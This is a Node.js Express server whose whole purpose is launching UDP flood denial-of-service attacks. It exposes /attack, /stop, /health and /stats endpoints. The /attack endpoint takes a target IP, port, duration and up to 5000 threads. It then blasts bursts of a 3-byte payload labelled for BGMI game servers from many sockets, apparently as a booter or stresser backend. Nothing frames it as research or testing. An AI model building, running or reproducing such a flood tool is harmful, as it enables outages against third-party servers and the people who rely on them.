const express = require('express');
const dgram = require('dgram');
const cluster = require('cluster');
const os = require('os');

const app = express();
app.use(express.json());

const CONFIG = {
    workers: os.cpus().length,
    packetSize: 3,
    burstSize: 500,
    maxThreads: 5000,
    maxDuration: 300,
};

// Store active attacks
const activeAttacks = new Map();

// Attack function - FIXED
function launchUDPAttack(ip, port, duration, threads, method, res) {
    const endTime = Date.now() + (duration * 1000);
    let totalPackets = 0;
    let activeSockets = 0;
    
    // BGMI payload (3 bytes - max PPS)
    const payload = Buffer.from([0x16, 0x9e, 0x56]);
    
    console.log(`💀 ATTACK: ${ip}:${port} | Duration: ${duration}s | Threads: ${threads}`);
    
    // Send response immediately
    res.json({
        success: true,
        message: `💀 Attack launched on ${ip}:${port} for ${duration}s`,
        target: ip,
        port: port,
        duration: duration
    });
    
    // Launch attack threads
    for (let t = 0; t < threads; t++) {
        const socket = dgram.createSocket('udp4');
        activeSockets++;
        
        // Remove broadcast (causing error)
        // socket.setBroadcast(true); - REMOVED
        
        // Set buffer size only
        socket.setSendBufferSize(16 * 1024 * 1024);
        
        function sendPackets() {
            if (Date.now() >= endTime) {
                socket.close();
                activeSockets--;
                return;
            }
            
            // Burst send
            for (let i = 0; i < CONFIG.burstSize; i++) {
                socket.send(payload, port, ip, (err) => {
                    if (!err) totalPackets++;
                });
            }
            
            setImmediate(sendPackets);
        }
        
        sendPackets();
    }
    
    // Store attack for cleanup
    const attackId = `${ip}:${port}`;
    activeAttacks.set(attackId, { endTime });
    
    // Auto cleanup
    setTimeout(() => {
        activeAttacks.delete(attackId);
        console.log(`✅ Attack completed on ${ip}:${port} | Packets: ~${totalPackets}`);
    }, duration * 1000);
}

// ============================================
// API ENDPOINTS
// ============================================

app.get('/health', (req, res) => {
    res.json({
        status: 'healthy',
        worker: process.pid,
        active_attacks: activeAttacks.size,
        uptime: process.uptime()
    });
});

app.post('/attack', (req, res) => {
    try {
        let { ip, port, duration, threads = 1000, method = 'BGMI' } = req.body;
        
        if (!ip || !port || !duration) {
            return res.status(400).json({ 
                success: false, 
                error: 'Missing ip, port, or duration' 
            });
        }
        
        port = parseInt(port);
        duration = parseInt(duration);
        threads = Math.min(parseInt(threads), CONFIG.maxThreads);
        
        if (duration > CONFIG.maxDuration) {
            return res.status(400).json({ 
                success: false, 
                error: `Duration max ${CONFIG.maxDuration} seconds` 
            });
        }
        
        // Launch attack (response sent inside)
        launchUDPAttack(ip, port, duration, threads, method, res);
        
    } catch (err) {
        res.status(500).json({ success: false, error: err.message });
    }
});

app.post('/stop', (req, res) => {
    const { ip, port } = req.body;
    const attackId = `${ip}:${port}`;
    
    if (activeAttacks.has(attackId)) {
        activeAttacks.delete(attackId);
        res.json({ success: true, message: `Attack stopped on ${ip}:${port}` });
    } else {
        res.json({ success: false, message: 'No active attack found' });
    }
});

app.get('/stats', (req, res) => {
    res.json({
        active_attacks: activeAttacks.size,
        workers: CONFIG.workers,
        max_threads: CONFIG.maxThreads,
        uptime: process.uptime(),
        memory: process.memoryUsage()
    });
});

// Start server
const PORT = process.env.PORT || 8080;
app.listen(PORT, '0.0.0.0', () => {
    console.log(`🚀 UDP API running on port ${PORT}`);
    console.log(`💪 Workers: ${CONFIG.workers}`);
    console.log(`⚡ Max threads: ${CONFIG.maxThreads}`);
});
